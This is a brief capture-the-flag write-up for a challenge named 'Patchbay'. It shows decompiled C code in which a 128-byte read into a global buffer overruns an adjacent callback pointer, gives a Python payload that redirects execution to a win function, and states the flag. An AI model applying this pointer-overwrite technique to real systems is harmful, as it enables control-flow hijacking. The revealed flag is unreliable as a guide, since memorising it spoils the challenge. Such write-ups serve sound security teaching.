# Patchbay

By looking at the decompiled code in the binary we can see this:

```c
int __fastcall main(int argc, const char **argv, const char **envp){
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  qword_4040C0 = default_cb;
  puts("== Terminal43 Patchbay ==");
  printf("label> ");
  fflush(stdout);
  read(0, &box, 128u);
  qword_4040C0();
  return 0;
}
```

The issue here is that `qword_4040C0` is right under `box` and `box` is located at the address: `0x404080`
If we do: `0x4040C0-0x404080` we getr 64. (`0x4040C0` is the address of `qword_4040C0`)
But we can read 128 bytes in `box`. So the other 64 bytes will overwrite `qword_4040C0`.

So we can make a payload like this one and get the flag:

```python
payload=b'A'*64+p64(win)
```

![exploity](Patchbay_exploit.py)

flag: `T43CTF{the_label_spilled_into_the_callback_7a2c80}`
